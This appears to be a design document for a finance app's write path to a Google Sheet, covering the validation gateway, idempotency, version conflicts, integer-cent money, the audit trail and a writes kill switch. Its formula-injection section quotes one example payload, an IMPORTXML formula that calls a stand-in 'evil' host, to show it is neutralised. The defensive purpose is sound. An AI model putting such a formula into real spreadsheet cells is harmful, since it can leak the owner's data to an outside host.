# Write model — how a change reaches the Google Sheet

This is the contract for every mutation in the system. It applies identically to
the web app, the mobile app and the MCP server, because all three call the same
gateway.

```text
Web / Mobile / MCP
      │  httpOnly session cookie  (web + mobile)
      │  Bearer token + scopes    (remote MCP)
      ▼
api/_lib/handler.ts      validate → scope → CSRF → rate limit → kill switch
      │  server-only Apps Script POST (the token is never in a URL)
      ▼
google-apps-script/Code.gs
      │  1. authorize      constant-time API_TOKEN check
      │  2. validate      field-level rules
      │  3. lock          LockService.getScriptLock()
      │  4. idempotency   replay guard, checked before AND under the lock
      │  5. locate row    by app-managed id
      │  6. version check expectedSyncVersion vs the stored value
      │  7. apply         one row, all strings through libSafeCell_
      │  8. audit         append to Finance Audit v1
      │  9. invalidate    bump the cache generation
      ▼
Google Sheet
```

## 1. Where writes go, and where they never go

**Never written** (read-only, formula- or import-driven):

| Sheet | Why |
|---|---|
| `Transaksionet` | 50k-row legacy ledger with formula columns (`Në shpenzime?`, `Viti`, `Muaji`). Appending risks breaking the column formulas. |
| `Në pritje` | Legacy receivables with no id or version column, so writes could not be idempotent or concurrency-safe. |
| `Borxhet` | Same reason: no id, no version, payment history would be destroyed by an in-place edit. |
| `Llogaritë v2` | Formula/import driven. **Account creation is intentionally locked** — see below. |
| `Ballina`, `Analitika`, `Abonimet v2` | Calculated reporting. |
| `Paysera` / `TEB` / `OneFor` / `PayPal` / `Raiffeisen` | Account-specific bank imports. |
| `Informacionet` and supporting lists | Bank metadata; IBAN/SWIFT must never reach a client. |
| `Objektivi Financiar 2026`, `Grafikat`, `Anita Money Tracker` | Derived or auxiliary. |

**Written only to app-managed sheets**, created on demand by the
`setupWorkbook` action and documented in [sheet-map.md](./sheet-map.md). These
carry the metadata the legacy sheets have no room for: `ID`,
`IdempotencyKey`, `SyncVersion`, `KrijuarMe`, `PerditesuarMe`, `Burimi`,
`Actori`, `Statusi`.

**The two exceptions**, both label- or coordinate-verified value cells in
`Buxheti`:

- `updateBudget` writes a category **limit** (column F), located by its exact
  label in column E — never by row offset. The **spent** column (G) is
  formula-driven and is never written. A category name that does not exist
  returns `sheet_mismatch` rather than creating a row.
- `updateCarGoal` writes the target cell (row 17, column B) and the minimum
  monthly cell (row 21, column B). The derived current balance (row 19) is read
  only.

### Why account creation is locked

`Llogaritë v2` holds a formula/import-derived balance per account. Writing a row
there would either be overwritten on the next bank import, or — if a formula is
injected over it — silently corrupt the total balance that every dashboard
figure depends on. The Add Account control is therefore **deliberately disabled
with an explanation**, not left as a dead button. The correct place to add an
account is the bank import sheet it feeds from, which is outside this app.

## 2. Metadata on every app-managed record

`ID` · `IdempotencyKey` · `SyncVersion` · `KrijuarMe` · `PerditesuarMe` ·
`Burimi` (`web|mobile|mcp|recurring|import`) · `Actori` · `Statusi`
(`active|void|cancelled|archived`).

`Statusi` is what makes "void" different from "delete": a voided row stays in the
sheet, is excluded from every calculation by `isVoided()`, and the action is
audited. **No financial record is ever physically destroyed.**

## 3. Idempotency

A mutation may carry `idempotencyKey` (body field or `Idempotency-Key` header —
the header wins). When present:

1. `Finance Idempotency v1` is checked **before** the lock, so a duplicate does
   not queue behind the original.
2. It is checked **again under the lock**, closing the race where two identical
   requests arrive concurrently.
3. On success the resulting entity is stored against the key.
4. A repeated call with the same key returns the stored entity with
   `replayed: true` and performs no second write.
5. Reusing a key for a *different* action is rejected with `duplicate_request` —
   a key is never silently reinterpreted.

The client layer generates a key once per user intent (not per render), so a
double-click or a manual retry cannot duplicate a payment. **The gateway never
auto-retries a write**: a retry that is not idempotency-keyed would create a
second record.

## 4. Optimistic concurrency

Any update accepts `expectedSyncVersion`. The stored `SyncVersion` is compared
under the lock; a mismatch returns:

```json
HTTP 409
{ "ok": false, "error": { "code": "version_conflict", "message": "This record has changed since it was loaded." } }
```

The write is **not** applied. Without `expectedSyncVersion` the update proceeds
and bumps the version — appropriate for a client that just created the record.

## 5. Money

- Integer cents everywhere inside the domain, the wire contracts and the Sheet.
- A decimal appears only at two boundaries: a human input field, and the
  `Shuma` cell display. `toCents` / `libToCents_` is the single conversion point.
- `quantityMilli` stores quantities in thousandths so fractional line items are
  exact: `round(quantityMilli * unitPriceCents / 1000)` is pure integer maths.
- **EUR and USD are never converted or merged.** A currency exchange is an
  explicit transaction type that requires the user to supply the rate they
  actually got. The system never fetches or infers one.

## 6. Spreadsheet formula injection

Every string written to a cell goes through `libSafeCell_`, which prefixes a
leading `=`, `+`, `-`, `@`, tab or CR with an apostrophe. A description of
`=IMPORTXML("http://evil","//a")` is stored as inert text and cannot execute in
the owner's workbook. `libUnescapeCell_` is the exact inverse, applied only when
reading app-managed cells, so a stored value round-trips cleanly and a legacy
Albanian value that genuinely starts with an apostrophe is never altered.

The same rule is applied to CSV export through `libCsvCell_`.

## 7. Header verification

Every app-sheet access goes through `appSheet_(key)`, which resolves the
required headers by name. A missing or renamed column returns `sheet_mismatch`
listing the expected names. **Column positions are never guessed**, and no write
is attempted after a failed verification.

## 8. Audit trail

`Finance Audit v1` records entity type, entity id, action, timestamp, actor,
source, request id, idempotency key and the version transition. The `Summary`
column is a short, non-sensitive description ("2 line items", "linked income
transaction created") — never the record payload. Amounts, notes and invoice
content are not duplicated into the audit sheet.

To inspect it from the app: `finance_get_audit_log` (MCP) or the Settings →
Diagnostics panel.

## 9. Cache invalidation

Reads are cached in the gateway process (4 min fresh, 15 min stale fallback) and
in Apps Script (60 s). A successful write invalidates exactly the affected read
keys — the mapping lives in `WRITE_INVALIDATES` in `packages/validation`. A
**rejected** write invalidates nothing, so a failed request cannot drop a warm
cache. Apps Script additionally bumps a monotonic cache generation so no cached
payload can outlive a write.

## 10. The kill switch

`FINANCE_WRITES_ENABLED` must be the exact string `true` for mutations to be
allowed. Anything else — unset, `1`, `yes`, `false` — means writes are **off**.

With writes off: reads work normally, and every mutation returns:

```json
HTTP 503
{ "ok": false, "error": { "code": "writes_disabled", "message": "FINANCE_WRITES_ENABLED is false on this deployment. Set it to true in Vercel to re-enable writes." } }
```

This is the financial emergency brake. See [security.md](./security.md) for the
full maintenance and recovery procedure.
